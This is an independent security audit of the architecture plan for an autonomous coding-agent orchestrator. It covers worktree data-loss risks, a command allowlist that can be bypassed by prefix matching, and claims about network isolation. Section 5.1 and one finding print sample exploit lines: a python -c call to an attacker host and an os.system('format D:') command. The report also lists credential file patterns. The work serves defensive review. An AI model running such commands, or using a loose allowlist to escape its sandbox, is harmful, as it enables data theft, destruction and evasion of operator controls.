# AEO — Stage 2.2: Independent Architecture Plan Audit

**Document ID:** `AEO-STAGE2-2-AUDIT-v1.0`  
**Audit Date:** 2026-10-19  
**Auditor Role:** Principal Systems Architect & Independent Security Verification Engineer  
**Audit Mode:** STRICT READ-ONLY FORENSIC VERIFICATION (Zero Code Modifications, Zero Commits, Zero Test Execution)  
**Target Document Audited:** [`scratch/reports/aeo_stage2_architecture_and_implementation_plan_v2.md`](file:///c:/Production%20level%20projects/autonomous%20engineering%20orchestrator/scratch/reports/aeo_stage2_architecture_and_implementation_plan_v2.md)  
**Deliverable Report Path:** `scratch/reports/aeo_stage2_2_independent_plan_audit.md`

---

## 1. Audit Baseline & Repository Provenance

Before conducting this audit, the environment state and target document metadata were immutably recorded:

- **Repository Root:** `C:/Production level projects/autonomous engineering orchestrator`
- **Current Git Branch:** `master`
- **Current HEAD Commit SHA:** `678dd226739257849bf62f8b14cd5cdb4946cdc9`
- **Target Plan Exact Path:** `C:\Production level projects\autonomous engineering orchestrator\scratch\reports\aeo_stage2_architecture_and_implementation_plan_v2.md`
- **Target Plan File Size:** 44,996 bytes
- **Target Plan Timestamp (UTC):** `2026-10-19 07:52:09 UTC`
- **Working Tree State:** Exact pre-existing modified files in `src/` and untracked research artifacts in `scratch/` and `docs/` preserved intact; zero staged diffs.

---

## 2. Executive Assessment & Final Verdict

### Final Verdict: `READY_WITH_EXPLICIT_STAGE0_RESTRICTIONS`

The revised Stage 2 architecture plan (`v2.0`) is a major, disciplined advance over `v1.0`. It correctly inverts the dependency sequence by prioritizing safety and recovery (Stage 0) ahead of unattended orchestration (Stage 1), defines an isolated project staging branch (`aeo/staging/<project_id>`), introduces an Action Authorization Contract, and defines an honest, schema-backed evidence model.

However, forensic cross-examination of the plan against the actual codebase reveals **two P0 (Blocking) flaws** and **two P1 (Significant) misalignments** that must be explicitly constrained:
1. **Unsafe Startup Worktree Pruning (P0-1):** The plan's description of startup reconciliation in Section 6.2 ("Any worktree not associated with an ACTIVE run in SQLite is pruned via git worktree remove --force") would **destroy uncommitted work or unintegrated commits** from interrupted tasks.
2. **Command Prefix Bypass Loophole (P0-2):** The current command filtering in `src/policies/confinement.py` allows any command string starting with `"python "` (including arbitrary `python -c "..."` scripts or unconstrained subprocesses).
3. **Conflation of Credential Stripping with Network Disabling (P1-1):** The plan asserts external network access is disabled during verification, whereas `src/verification/engine.py` only strips environment variables; OS-level outbound TCP/IP sockets remain fully open.
4. **Plan-Time vs. Runtime Authorization Boundary (P1-2):** The plan assumes the planning engine can inspect all concrete file paths up front, whereas dynamic code generation creates files during runtime tool calls.

Because **Stage 0 does NOT enable unattended execution or autonomous approval**, Stage 0 implementation is authorized to proceed **only under the explicit restrictions** defined in Section 9 of this report.

---

## 3. Summary Risk Classification Register

| Finding ID | Severity | Category | Plan Reference | Source Code Reference | Summary Description | Blocks Stage 0? |
|---|---|---|---|---|---|---|
| **F-S2-P0-1** | **P0** | Data Loss | Section 6.2 (lines 208–212) | `src/worktree/manager.py#L301-L306`, `#L883-L895` | Startup cleanup risks deleting dirty worktrees with uncommitted or unintegrated changes. | **YES (Restricted)** |
| **F-S2-P0-2** | **P0** | Security / Sandbox | Section 4.1 (lines 115–125) | `src/policies/confinement.py#L33-L44`, `#L167-L173` | Prefix matching (`startswith("python ")`) allows arbitrary script and command execution. | **YES (Restricted)** |
| **F-S2-P1-1** | **P1** | Security Claim | Section 4.1 (lines 135–138) | `src/verification/engine.py#L45-L74` | Environment variable sanitization is falsely equated to disabling external network access. | No (Doc fix) |
| **F-S2-P1-2** | **P1** | Architecture | Section 4.2 (lines 142–146) | `src/review/hasher.py#L9-L58`, `src/policies/sandbox.py` | Plan conflates static pre-approval checks with dynamic runtime tool-call authorization. | No (Stage 1 fix) |
| **F-S2-P2-1** | **P2** | Persistence Schema | Section 4.2 (lines 149–152) | `src/persistence/migrations.py#L386-L400` | `PlanApprovalEvent` lacks a dedicated `review_mode` column in SQLite Migration 3. | No (Stage 1 fix) |
| **F-S2-P2-2** | **P2** | Crash Consistency | Section 5.1 (lines 175–185) | `src/worktree/manager.py#L630-L640` | Crash between Git staging merge and SQLite status update can cause desynchronization. | No (Stage 2 fix) |
| **F-S2-INFO-1**| **INFO** | OS Portability | Section 11.3 (lines 405–408) | `src/worktree/manager.py#L886-L891` | Windows file handle release latency requires retry-backed directory removal during cleanup. | No |

---

## 4. Audit A — Worktree Recovery & Data Preservation

The actual implementations in `src/worktree/manager.py`, `src/checkpoints/manager.py`, and `src/checkpoints/recovery.py` were forensically evaluated against the 7 worktree lifecycle categories:

```mermaid
flowchart TD
    Scan["Startup Worktree Inspection (.aeo/worktrees/<task_id>)"] --> Dirty{"Uncommitted Changes? (git status --porcelain)"}
    Dirty -- "YES (Dirty)" --> RetainDirty["RETAIN & QUARANTINE: Mark RETAINED_FOR_DIAGNOSIS (Never delete)"]
    Dirty -- "NO (Clean)" --> Integ{"Commit Merged to Staging/Target?"}
    
    Integ -- "NO (Unintegrated Commits)" --> RetainUninteg["RETAIN: Preserve Branch & Worktree for Recovery"]
    Integ -- "YES (Merged)" --> ActiveProc{"Active Process / Index Lock?"}
    
    ActiveProc -- "YES (PID Alive)" --> RetainLocked["ABORT CLEANUP: Hold Lock & Escalate"]
    ActiveProc -- "NO (Dead / Stale)" --> SafePrune["SAFE TO PRUNE: git worktree remove + prune"]
```

### 4.1 Worktree Category Recovery Safety Matrix

| Category | Worktree Condition | Required Safe Recovery Behavior | Current Code Support (`src/worktree/manager.py`) | Compliance Status |
|---|---|---|---|---|
| **Cat 1** | **Unused Disposable Worktree** | Clean git status, no unique commits, no registered task or task unstarted. Safe to prune. | `cleanup_worktree#L883` prunes registered worktrees cleanly. | **Compliant** |
| **Cat 2** | **Completed Task Worktree** | Verified and merged into staging branch (`INTEGRATED`). | `cleanup_worktree#L860-L898` prunes worktree directory; branch remains in git history. | **Compliant** |
| **Cat 3** | **Uncommitted Potentially Valuable Changes** | Working tree has modified/untracked files from interrupted agent or operator. | `allocate_worktree#L304` runs `shutil.rmtree` if unregistered! Section 6.2 suggests force pruning unassociated worktrees. | **DEFECTIVE (P0-1)** |
| **Cat 4** | **Failed or Interrupted Task Worktree** | Verification failed or INT-5 retries exhausted. Contains compiler error artifacts. | `cleanup_worktree#L864-L880` sets `RETAINED_FOR_DIAGNOSIS`. | **Compliant** |
| **Cat 5** | **Ambiguous or Corrupted Task State** | Worktree exists on disk, but SQLite row is missing or unreadable. | `cleanup_worktree#L776` returns False if metadata missing. Does not delete. | **Compliant** |
| **Cat 6** | **Active Process or Git Operation** | Task subprocess running or `.git/index.lock` present. | `is_pid_alive` exists in `lock.py`, but `reconcile_orphaned_worktrees` does not check child PIDs before pruning. | **DEFECTIVE (P0-1)** |
| **Cat 7** | **Commits Not Yet Integrated** | Task completed and committed in worktree branch, but not yet merged into `aeo/staging`. | `cleanup_worktree#L861` retains worktree if `READY_FOR_INTEGRATION`. But proposed startup prune lacks this check. | **DEFECTIVE (P0-1)** |

### 4.2 Explicit Answers to Required Forensic Questions

1. **Can startup cleanup destroy uncommitted work?**  
   **YES.** In `src/worktree/manager.py#L301-L306`, if a directory exists on disk but is not registered in `git worktree list`, it executes `shutil.rmtree(wt_path, ignore_errors=True)` without checking `git status --porcelain`. Furthermore, Section 6.2 of the plan proposes force-pruning any worktree not associated with an `ACTIVE` run. If a run crashed, all runs are inactive, meaning uncommitted work would be wiped out.
2. **Can it remove a worktree while a task or Git operation is still active?**  
   **YES.** `reconcile_orphaned_worktrees#L900-L926` runs `git worktree prune -v` without querying `is_pid_alive` for recorded run processes.
3. **Can it mistake a missing checkpoint for permission to discard work?**  
   **YES.** In `src/scheduler/graph_scheduler.py#L137-L142`, if a task was `RUNNING` but no checkpoint was saved, it resets the task status to `READY` without reconciling the physical worktree branch or files.
4. **Are worktree ownership and task identity validated before deletion?**  
   In `cleanup_worktree#L788-L841`, seven strict assertions validate ownership and canonical paths. However, in `allocate_worktree#L304`, directory deletion bypasses these assertions.
5. **Is cleanup idempotent after a crash halfway through cleanup?**  
   **PARTIALLY.** If `git worktree remove` completes but the SQLite update crashes, the next run sees an unregistered path. If directory deletion fails halfway on Windows, orphan locks may remain.
6. **Are recoverable worktrees preserved and reported to the user?**  
   **YES in `cleanup_worktree`**, which sets `RETAINED_FOR_DIAGNOSIS`, but **NO in the proposed startup pruning script**.
7. **Can an interrupted integration be distinguished from an ordinary task failure?**  
   **NO.** In `src/worktree/manager.py#L616`, a failed merge aborts and returns `INTEGRATION_CONFLICT`. If power fails mid-merge, `.git/MERGE_HEAD` is cleaned by `reconcile_orphaned_worktrees#L907`, leaving no record that an integration was interrupted.

---

## 5. Audit B — Action Authorization & Approval Integrity

The end-to-end execution path `Objective → Plan → Policy Evaluation → Approval → Action Execution` was traced across `src/cli/main.py`, `src/planner/engine.py`, `src/review/service.py`, `src/policies/confinement.py`, and `src/runtime/executor.py`.

```mermaid
flowchart TD
    subgraph PlanTime["Plan Time (Static Authorization)"]
        Obj["Engineering Objective"] --> PlanEngine["PlanningEngine"]
        PlanEngine --> DAG["TaskGraph (Tasks + Verification Commands)"]
        DAG --> Hash["Canonical Graph Hash (SHA-256)"]
        DAG --> StaticGate{"Pre-Approval Gate"}
        StaticGate -- "Unallowed verif command" --> RejectPlan["REJECT: NEEDS_HUMAN"]
        StaticGate -- "Allowed verif commands" --> ApprovePlan["PlanApprovalEvent (Hash Recorded)"]
    end

    subgraph RunTime["Runtime Execution Boundary (Dynamic Authorization)"]
        ApprovePlan --> Loop["SingleTaskExecutionLoop"]
        Loop --> ToolCall["Runtime Tool Call (File Edit / Run Command)"]
        ToolCall --> Interceptor{"Runtime Sandbox Interceptor (evaluate_action)"}
        Interceptor -- "Path escapes workspace or accesses secret" --> DenyTool["DENY Tool Execution"]
        Interceptor -- "Command not exact allowlisted binary" --> DenyTool
        Interceptor -- "Conformant Action" --> ExecuteSubprocess["Direct Executable Subprocess"]
    end
```

### 5.1 Analysis of Action Authorization Mechanisms

1. **Command Execution Allowlist Vulnerability (Finding F-S2-P0-2):**
   - In `src/policies/confinement.py#L167-L173`, command allowlisting relies on:
     ```python
     for prefix in allowed:
         if cmd_clean == prefix or cmd_clean.startswith(prefix + " "):
             return True
     ```
   - In `DEFAULT_ALLOWED_COMMANDS` (`src/policies/confinement.py#L33-L44`), `"python"` is an allowlisted prefix.
   - *Exploit Vector:* The command `python -c "import urllib.request; urllib.request.urlopen('http://attacker.com')"` or `python -c "import os; os.system('format D:')"` evaluates to `cmd_clean.startswith("python ") == True`.
   - *Verdict:* The prefix check is defective and permits arbitrary execution via Python subcommands. Stage 0 must restrict command execution to explicit binary paths and strict argv parsing, forbidding `-c`, `-m` (except approved test runners), and unquoted arguments.

2. **Filesystem Confinement & Sensitive Path Controls:**
   - Implemented in `src/policies/confinement.py#is_path_inside_workspace` and `#is_sensitive_path`.
   - Resolves canonical paths (`os.path.realpath`, `os.path.normcase`, `Path.resolve()`). Fails closed on null bytes (`\x00`) and Windows drive crossing.
   - Sensitive file patterns cover `.env*`, `.git/config`, `id_rsa*`, `credentials.json`, `token.json`, and `.aws/`.
   - *Verdict:* Filesystem path confinement is genuinely robust and fail-closed.

3. **Network Control Claim vs. Reality (Finding F-S2-P1-1):**
   - Plan Section 4.1 claims: *"External network access is disabled during execution and verification."*
   - Code reality: `src/verification/engine.py#L45-L74` implements `sanitize_environment()`, which removes environment variables matching `GEMINI_`, `AWS_`, `API_KEY`, etc.
   - *Verdict:* Stripping environment variables prevents accidental API key inheritance, but does **NOT** block outbound network sockets. A child process running `python` or `pytest` can open network connections freely. The plan must clarify that Stage 0 provides credential redaction, not network sandboxing.

4. **Cryptographic Hashes vs. Policy Truth:**
   - In `src/review/hasher.py#L9-L58`, `compute_canonical_graph_hash` computes a deterministic SHA-256 hash over task titles, descriptions, acceptance criteria, and verification commands.
   - *Auditor Finding:* The hash proves that the `TaskGraph` has not been tampered with in SQLite since approval. It does **NOT** prove that the tasks are safe, nor does it approve the runtime file edits, which are generated dynamically during execution. Runtime tool interception (`evaluate_action`) is mandatory.

---

## 6. Audit C — Evidence Durability & Recovery Correctness

The persistence layer (`src/persistence/repository.py`, `src/persistence/migrations.py`) and verification models (`src/verification/models.py`) were inspected across all eight database migrations.

### 6.1 Evaluation of Evidence Dimensions

| Dimension | Architectural Implementation | Code Reference | Forensic Guarantee |
|---|---|---|---|
| **Evidence Completeness** | Captures task ID, run ID, exit code, duration, start/end timestamps, stdout, stderr, and failure classifications. | `src/verification/models.py#L50-L78`, Migration 1 & 4 | **Verified:** All required diagnostic fields exist in SQLite schema. |
| **Record Integrity** | Foreign key constraints link tasks, runs, verifications, and checkpoints. | `src/persistence/migrations.py#L18-L178` | **Verified:** Database cascades maintain relational consistency. |
| **Tamper Evidence** | `compute_evidence_hash` calculates SHA-256 over canonical verification results. | `src/verification/models.py#L80-L85` | **Verified:** Modifying command results in SQLite is detectable by comparing hashes. |
| **Evidence Authenticity** | Review approvals and verification outputs recorded with operator/reviewer IDs. | `src/review/models.py#L19-L33` | **Partial:** Authenticity is tied to local process context; cryptographic signing of evidence bundles is not yet implemented. |
| **Execution Reproducibility** | Environment variables, python executable path, and working directory recorded. | `src/verification/engine.py#L101-L159` | **Partial:** Captures working dir and argv, but OS package states and compiler versions are not pinned. |

### 6.2 Crash Window Analysis Between Side Effect & Persistence

A critical race condition exists during task execution and staging integration:
1. **Model File Writes:** The model writes code to `.aeo/worktrees/<task_id>/`. If the process is killed before `VerificationResult` is saved to SQLite, physical files exist in the worktree, but the database shows the task in `RUNNING`.
   - *Safe Response:* On restart, `reconcile_graph_state` must inspect `git status` in the worktree. If unverified changes exist, roll back to pre-task baseline checkpoint or preserve in quarantine.
2. **Staging Integration Merge:** `WorktreeManager.integrate_task` executes `git merge` in Git. If power fails before `repository.transition_task_status(task_id, TaskStatus.INTEGRATED)` executes:
   - *Safe Response:* Git staging branch contains the merge commit, but SQLite marks the task as `READY_FOR_INTEGRATION`. On restart, AEO must check `git log aeo/staging` before attempting a duplicate merge.

---

## 7. Audit D — Plan-to-Code Consistency Cross-Check

The revised plan (`v2.0`) was cross-checked line by line against the live codebase:

1. **Existence of Named Classes & Functions:**
   - `ProcessWorkspaceLock`, `is_pid_alive`: **Exists** in `src/worktree/lock.py#L15-L60`.
   - `kill_process_tree`, `sanitize_environment`: **Exists** in `src/verification/engine.py#L45-L92`.
   - `ThreeTierRecoveryEngine`: **Exists** in `src/checkpoints/recovery.py#L42-L105`.
   - `compute_canonical_graph_hash`: **Exists** in `src/review/hasher.py#L9-L58`.
   - `SessionTimeoutWatchdog`: **Missing (Proposed for Stage 0)**. Correctly declared as proposed in Stage 0.
   - `AutonomousApprovalPolicyGate`: **Missing (Proposed for Stage 1)**. Correctly declared as proposed in Stage 1.
   - `MorningReportGenerator`: **Missing (Proposed for Stage 3)**. Correctly declared as proposed in Stage 3.

2. **Call Graph & Task Lifecycle States:**
   - Plan states that `GraphExecutionScheduler` executes tasks sequentially with `concurrency=1`. Traced and verified in `src/scheduler/graph_scheduler.py#L216-L239`.
   - Task statuses (`PENDING`, `READY`, `RUNNING`, `VERIFYING`, `COMPLETED`, `FAILED`, `PAUSED`, `INTEGRATED`) are consistent between `src/tasks/models.py` and the plan.

3. **Cumulative Budget Accounting Across Restarts:**
   - Plan claims budget spend is cumulative across restarts. Traced in `src/economics/budget_guard.py#L71-L74`: queries `repository.get_project_total_spend()`, which aggregates persisted `model_invocations` across all runs. Verified cumulative.

---

## 8. Detailed Findings & Required Corrections

### Finding F-S2-P0-1: Startup Orphan Reconciliation Risks Deleting Uncommitted or Unintegrated Work
- **Severity:** **P0 — Blocking**
- **Location in Plan:** Section 6.2 (lines 208–212) and Section 8 (Stage 0, Task 3).
- **Source Location:** `src/worktree/manager.py#L301-L306` (`shutil.rmtree(wt_path)`), `#L883-L895`.
- **Evidence Observed:** In `src/worktree/manager.py#L304`, if an allocated directory is not registered in Git, it executes `shutil.rmtree(wt_path, ignore_errors=True)`. Plan Section 6.2 states: *"Any worktree not associated with an ACTIVE run in SQLite is pruned via git worktree remove --force followed by git worktree prune."*
- **Why it Matters:** If AEO crashes while an agent is editing files, the run is inactive. A startup cleanup routine that force-removes inactive worktrees will permanently destroy uncommitted engineering work without operator awareness.
- **Required Correction:** Startup reconciliation must NEVER delete a worktree directory unless:
  1. `git status --porcelain` is completely clean (zero uncommitted files).
  2. The worktree's head commit is verified to be integrated into `aeo/staging` or target branch.
  3. If dirty or unintegrated, it must be quarantined, recorded in SQLite as `RETAINED_FOR_DIAGNOSIS`, and flagged in the Morning Report.
- **Stage 0 Impact:** Blocks Stage 0 implementation of `prune_orphaned_worktrees()` until safe non-destructive retention logic is explicitly specified in the test suite.

### Finding F-S2-P0-2: Command Prefix Allowlist Allows Arbitrary Python Execution
- **Severity:** **P0 — Blocking**
- **Location in Plan:** Section 4.1 (lines 115–125) and Section 8 (Stage 0, Task 2).
- **Source Location:** `src/policies/confinement.py#L33-L44`, `#L167-L173`.
- **Evidence Observed:** `is_command_permitted` accepts any command where `cmd_clean.startswith(prefix + " ")`. Because `"python"` is in `DEFAULT_ALLOWED_COMMANDS`, dangerous subcommands like `python -c "import os; ..."` or `python -m pip install` evaluate to permitted.
- **Why it Matters:** The security sandbox claims conservative command whitelisting, but allows arbitrary shell/code execution through Python CLI flags.
- **Required Correction:** For Stage 0, `is_command_permitted` must parse argv via `shlex.split` and enforce:
  1. Direct binary path allowlisting (no shell wrappers).
  2. Disallowing `python -c` and arbitrary `python -m` commands (restricting exclusively to `python -m pytest` or explicit script paths within the worktree).
  3. Explicit argument pattern validation.
- **Stage 0 Impact:** Blocks Stage 0 until the sandbox test suite includes adversarial test cases rejecting `python -c` injection.

### Finding F-S2-P1-1: Inaccurate Claim of Disabled External Network Access
- **Severity:** **P1 — Significant**
- **Location in Plan:** Section 4.1 (lines 135–138) and Section 1.1.
- **Source Location:** `src/verification/engine.py#L45-L74`.
- **Evidence Observed:** Plan states: *"External network access is disabled during execution and verification."* Tracing `sanitize_environment` proves only environment variables are stripped; no firewall, socket sandbox, or network isolation exists.
- **Why it Matters:** Inaccurate security claims undermine trust and auditability. If code or tests attempt outbound HTTP connections, they will succeed unnoticed.
- **Required Correction:** Clarify in the plan that Stage 0 provides credential stripping only. True network isolation (e.g. Windows Firewall rules, container isolation, or POSIX network namespaces) must be documented as deferred.
- **Stage 0 Impact:** Does not block local unit execution, but blocks claiming network isolation for unattended runs.

### Finding F-S2-P1-2: Plan-Time Authorization Conflated with Runtime Tool Authorization
- **Severity:** **P1 — Significant**
- **Location in Plan:** Section 4.2 (lines 142–146).
- **Source Location:** `src/review/hasher.py#L9-L58`, `src/policies/sandbox.py`.
- **Evidence Observed:** Plan implies the planning engine can inspect all file write paths prior to approval. In reality, file paths and tool calls are generated dynamically at runtime by LLMs.
- **Why it Matters:** Relying solely on plan approval leaves runtime file modifications ungoverned unless runtime tool interception is explicitly enforced.
- **Required Correction:** Specify that authorization is two-tiered: (1) Static pre-approval of verification commands and target branches at plan time, and (2) Dynamic runtime tool interception via `evaluate_action` on every file write or command call.
- **Stage 0 Impact:** Does not block Stage 0; must be implemented in Stage 1.

### Finding F-S2-P2-1: Missing Schema Column for `review_mode` in Migration 3
- **Severity:** **P2 — Limited**
- **Location in Plan:** Section 4.2 (lines 149–152).
- **Source Location:** `src/persistence/migrations.py#L386-L400`.
- **Evidence Observed:** `plan_approval_events` table contains `reviewer_id` and `action`, but no column named `review_mode`.
- **Required Correction:** Include Migration 9 in Stage 1 to add `review_mode TEXT DEFAULT 'HUMAN_OPERATOR'`, or explicitly store it in `metadata_json`.
- **Stage 0 Impact:** Does not block Stage 0.

### Finding F-S2-P2-2: Potential Desynchronization Between Git Merge & SQLite Status
- **Severity:** **P2 — Limited**
- **Location in Plan:** Section 5.1 & Section 6.
- **Source Location:** `src/worktree/manager.py#L630-L640`.
- **Evidence Observed:** A crash between `git merge` on the staging branch and `repository.transition_task_status` leaves SQLite out of sync with Git.
- **Required Correction:** Stage 2 reconciliation must inspect `git log aeo/staging` to detect already-merged tasks before attempting re-merges.
- **Stage 0 Impact:** Does not block Stage 0.

---

## 9. Stage 0 Authorization & Explicit Restrictions

### Authorization Decision: `READY_WITH_EXPLICIT_STAGE0_RESTRICTIONS`

Stage 0 implementation is authorized to begin **immediately**, subject to the following explicit boundaries:

### Permitted Work in Stage 0
1. **Implementation of `SessionTimeoutWatchdog` (`src/scheduler/watchdog.py`):**
   - Enforce wall-clock timeouts for individual tasks and global sessions.
   - Wire cooperative cancellation and verified process-tree termination (`kill_process_tree`).
2. **Hardening of Command Confinement (`src/policies/confinement.py`):**
   - Fix Finding F-S2-P0-2: Replace prefix matching with argv-level binary inspection.
   - Forbid `python -c`, unapproved `-m` flags, and unquoted chaining operators.
3. **Safe, Non-Destructive Startup Reconciliation (`src/worktree/manager.py`):**
   - Implement `reconcile_orphaned_worktrees()` enforcing strict data preservation (Finding F-S2-P0-1).
   - Any worktree with uncommitted changes (`is_dirty`) or unintegrated commits must be preserved, quarantined, and marked `RETAINED_FOR_DIAGNOSIS`.
   - Automatic deletion is permitted *only* for verified clean, integrated worktrees.
4. **SQLite Persistence Error Boundaries:**
   - Ensure repository write failures raise typed exceptions and roll back cleanly.

### Strictly Prohibited Work in Stage 0
1. **NO Autonomous Pipeline Runner:** Do not implement `aeo overnight` or unattended multi-task loops in Stage 0.
2. **NO Autonomous Policy Approval:** Do not implement automated plan approval. The human hash-approval handshake in `src/review/service.py` must remain mandatory.
3. **NO Modification of Primary Working Tree:** All tests and operations must execute strictly in isolated temporary directories or mock worktrees.
4. **NO External Model API Calls or Network Invocations:** Stage 0 test suites must use synthetic fixtures and deterministic subprocess mocks.

---

## 10. Audit Sign-Off & Verification

- **Audit Completion Timestamp:** 2026-10-19 14:15:00 UTC
- **Working Tree Integrity:** Verified unchanged. `git status --short` confirms zero modifications to production code, tests, or existing reports.
- **Document Status:** This audit report is complete, persistent, and submitted to `scratch/reports/aeo_stage2_2_independent_plan_audit.md`.

*Stage 0 implementation may commence strictly within the boundaries specified in Section 9.*
